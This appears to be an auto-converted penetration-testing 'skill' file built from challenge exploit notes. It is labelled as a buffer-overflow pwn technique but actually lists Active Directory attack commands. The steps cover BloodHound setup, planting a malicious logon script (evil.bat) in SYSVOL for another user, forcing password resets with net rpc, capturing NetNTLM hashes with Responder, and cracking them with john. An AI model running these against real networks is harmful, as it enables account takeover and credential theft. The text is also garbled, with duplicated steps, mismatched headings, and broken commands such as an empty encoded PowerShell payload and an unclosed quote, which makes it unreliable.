---
id: challenge-index-a127b8
name: index (e327ea)
description: We use BloodHound Community Edition. The following command starts the Docker Compose of the BloodHound. After that, we can use the web UI by accessing to localhost:8080 in web browser. Login with the username admin and the password which is displayed the log when executing the above command. To specify arbitrary ip and port, set the environment variables on our attack machine:
category: pwn
triggers: [index, buffer_overflow, unknown]
tools: [gobuster, curl, python, file, john, docker, responder, dig, nslookup]
artifacts: [.yml, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-e2d2fad44b34
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [bloodhound]
---
# index

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-e2d2fad44b34.json` (`TECH-47DF7336F61D6112`)
**Source validation:** `imported`

## When to use

- index
- buffer_overflow
- Unknown

## Steps

### 1. 1. Run BloodHound

We use BloodHound Community Edition. The following command starts the Docker Compose of the BloodHound. After that, we can use the web UI by accessing to localhost:8080 in web browser. Login with the username admin and the password which is displayed the log when executing the above command. To specify arbitrary ip and port, set the environment variables on our attack machine:

```bash
curl -L https://ghst.ly/getbhce > docker-compose.yml
sudo docker-compose down -v # If you want to reset the password of BloodHound...
sudo docker-compose pull && sudo docker-compose up
```

### 2. 1. Run BloodHound (command 2)

We use BloodHound Community Edition. The following command starts the Docker Compose of the BloodHound. After that, we can use the web UI by accessing to localhost:8080 in web browser. Login with the username admin and the password which is displayed the log when executing the above command. To specify arbitrary ip and port, set the environment variables on our attack machine:

```bash
export BLOODHOUND_HOST={target_ip}
export BLOODHOUND_PORT=8090
```

### 3. Abuse Logon Script for Other Users

If the current user has the permission to write scripts in SYSVOL, we may be able to change other users logon script path. When the other user logs on, the .bat script will be executed.

```bash
# 1. Check the permission
icacls C:\Windows\SYSVOL\sysvol\example.local\scripts\

# 2. Modify/Add a malicious script
'powershell -e ' | OutFile -FilePath C:\Windows\SYSVOL\sysvol\example.local\scripts\evil.bat

# 3. Set logon script for the specified user
Set-ADUser -Identity VictimUser -ScriptPath '\\example.local\SYSVOL\example.local\scripts\evil.bat
```

### 4. Force Change Password Attack

If we found some username/password, and other usernames, we might be able to change other user passwords. The user needs to have GenericAll permission to change passwords of other users.

```bash
# -U: User credential who has the permission to change another user password
# -I: Target IP
# -S: Target server name
net rpc password "TargetUserName" "myPassw0rd@123" -U "UserName"%"Password" -I "{target_ip}" -S "EXAMPLE.LOCAL"
```

### 5. Naming Convention

If we found usernames list in Active Directory, we can modify usernames with naming convention. For instance,

**Expected:** john smith -> jsmith, j.smith, john.smith michael pole -> mpole, m.pole, michael.pole

### 6. DNS Configuration

Now check if the configuration is set correctly.

```bash
# PowerShell
$dnsip = ""
$index = Get-NetAdapter -Name 'Ethernet' | Select-Object -ExpandProperty 'ifIndex'
Set-DnsClientServerAddress -InterfaceIndex $index -ServerAddresses $dnsip
```

### 7. DNS Configuration (command 2)

Now check if the configuration is set correctly.

```bash
nslookup dc.example.com
```

### 8. Intercept NetNTLM Authentication

Start Responder to listen for any LLMNR, NBT-NS, WPAD requests. Leave Responder running until receiving some requests. If you get NTLM hash, crack it in local machine.

```bash
sudo responder -I
```

### 9. Intercept NetNTLM Authentication (command 2)

Start Responder to listen for any LLMNR, NBT-NS, WPAD requests. Leave Responder running until receiving some requests. If you get NTLM hash, crack it in local machine.

```bash
echo -n '' > hash.txt
john --format=netntlmv2 --wordlist=wordlist.txt hash.txt
```

## Placeholders to review

`BLOODHOUND_HOST`, `BLOODHOUND_PORT`, `SYSVOL`, `EXAMPLE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
